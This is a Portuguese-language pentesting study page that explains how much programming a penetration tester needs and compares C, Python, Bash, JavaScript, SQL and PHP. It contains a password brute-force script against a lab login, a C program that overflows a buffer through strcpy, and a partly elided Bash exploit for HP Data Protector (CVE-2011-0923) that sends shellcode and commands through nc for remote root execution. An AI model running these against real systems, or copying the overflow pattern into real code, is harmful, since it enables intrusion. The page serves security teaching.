# 💻 Programação

Todas as aplicações são feitas de código, como entender da segurança delas sem conhecer programação? Não dá! Quanto mais conhecimento nesse requisito, melhor. De fato a pessoa pentester não precisa ser uma grande programadora, na verdade já seria de bom tamanho saber fazer o mínimo de um code-review ou ser capaz de criar scripts/exploits direcionados para as análises, tais como um brute-force ou implementação de criptografia.

### Quanto eu preciso saber?

Bem menos do que a maioria imagina. No dia a dia de pentest, programação acaba servindo pra três coisas (da mais comum pra menos comum):

1. Ler um código e entender o que ele faz, seguindo por onde um dado entra, o que o programa faz com ele e onde ele vai parar. É isso que deixa você achar falha num code-review, entender um exploit antes de rodar e analisar um aplicativo decompilado.
2. Automatizar coisa repetitiva, como testar mil valores num parâmetro ou tratar a saída de uma ferramenta.
3. Adaptar o que já existe. Quase ninguém escreve exploit do zero, o normal é pegar um público e ajustar pro seu alvo.

Então saber ler bem vale mais do que escrever bonito. Uma boa é aprender uma linguagem direito (a gente sugere Python) e deixar as outras pra quando precisar, porque a lógica é a mesma e o que muda é só a forma de escrever.

{% code title="Um exemplo de automação: testar uma lista de senhas no login de um laboratório" %}
```python
import requests

for senha in open("senhas.txt"):
    senha = senha.strip()
    r = requests.post("http://10.10.10.5/login", data={"usuario": "admin", "senha": senha})
    if "Senha incorreta" not in r.text:
        print("Encontrada:", senha)
        break
```
{% endcode %}

Esse script tem oito linhas e faz em segundos o que na mão levaria horas, e é mais ou menos esse o tipo de código que você mais vai escrever.

### As linguagens

Existem muitas linguagens de programação, mas para a área de Segurança Ofensiva, estas são as mais importantes:



<details>

<summary><mark style="color:purple;">C/C++</mark></summary>

Das linguagens mais antigas, C e C++ são consideradas as bases mais importantes: os sistemas operacionais são escritos nelas, e até os interpretadores e máquinas virtuais de outras linguagens, como Python, JavaScript e Java, também. Aprendê-las é crucial no ramo da tecnologia da informação, principalmente C, pois estão muito presentes em sistemas operacionais e nos estudos de engenharia reversa e exploração de binários (como os arquivos ELF, do Linux), chegando até a exploração de Kernel. Um pequeno exemplo de um código em C vulnerável a Buffer Overflow (o `strcpy` copia o argumento para um espaço de 256 bytes sem conferir o tamanho):

```c
#include <stdio.h>
#include <string.h>

int main (int argc, char** argv){
    char buf[256];
    strcpy(buf, argv[1]);
    printf("%s\n", buf);
    return 0;
}
```



</details>

<details>

<summary><mark style="color:purple;">Python</mark></summary>

A linguagem mais prática da atualidade, Python é excelente para desenvolvimento dos mais variados exploits, a maioria dos scripts de Infosec encontrados por aí provavelmente estarão nessa linguagem. Para todas as áreas de TI, Python tem uma biblioteca, muitas vezes usei **selenium** ou **requests** para automatizar ataques, inclusive o BurpSuite (a ferramenta de proxy mais usada em Pentest) consegue, com uma extensão, transformar requisições em script de Python. Exemplo de uma requisição exportada do Burp para um script em Python:

```python
import requests

burp0_url = "https://dev.exemplo.com:443/app/v1/trocar_senha"
burp0_headers = {"Authorization": "Bearer b13d217d3e5a8ab802D6ccf4bca93e4",
                 "Accept-Encoding": "gzip, deflate", "Connection": "close"}
burp0_json={"nova_senha": "SuperSenha123", "senha_atual": "123456"}
requests.post(burp0_url, headers=burp0_headers, json=burp0_json)


```

</details>

<details>

<summary><mark style="color:purple;">Shell Script</mark></summary>

Linux é bastante importante como já vimos anteriormente, e Shell Scripting nada mais é do que uma maneira de combinar e automatizar os comandos do interpretador do sistema operacional. Assim como o Python, scripts em Bash são encontrados em incontáveis cenários, tanto em PoCs de CVEs quanto em qualquer coisa relacionada a servidores Linux, então entender isso é essencial. Exemplo de um exploit em Bash Script:

```sh
#!/bin/bash
# Exploit Title: HP Data Protector Remote Root Shell for Linux(CVE-2011-0923)
# Author: SZ
# Reference: http://www.zerodayinitiative.com/advisories/ZDI-11-055/

[ $# -lt 3 ] && echo -en "Syntax: `basename ${0}` <host> <port> <commands>\n" && exit 0

HOST=`echo ${@} | awk '{print $1}'`
PORT=`echo ${@} | awk '{print $2}'`
CMD=`echo ${@} | sed 's/'$HOST'.*'${PORT}'\ \ *//g'`
SC=""
SC=${SC}"\x00\x00\x00\xa4\x20\x32\x00\x20"
SC=${SC}"\x2d\x2d\x63\x68\x30\x6b\x73\x2d"
.
.
.
SC=${SC}"\x00\x00\x00\x00\x00\x00\x00\x00"
SC=${SC}"\x00\x00\x00\x00\x00\x00\x00\x00"

SHELLCODE=${SC}
( echo -en ${SHELLCODE} ; echo ${CMD} ) | nc -w1 ${HOST} ${PORT}
```

</details>

<details>

<summary><mark style="color:purple;">JavaScript, SQL e PHP</mark></summary>

Pra pentest Web vale conseguir pelo menos **ler** essas três, mesmo sem programar nelas:

* **JavaScript:** é o que roda no navegador. Ler o JavaScript de um site revela endpoints, parâmetros e, às vezes, segredos esquecidos. Também é a linguagem dos ataques de XSS.
* **SQL:** é a linguagem dos bancos de dados. Sem saber montar uma consulta simples, não dá para entender SQL Injection.
* **PHP:** ainda é a linguagem de boa parte dos sites, e a mais comum nos laboratórios.

```sql
SELECT nome, email FROM usuarios WHERE id = 1;
```

</details>
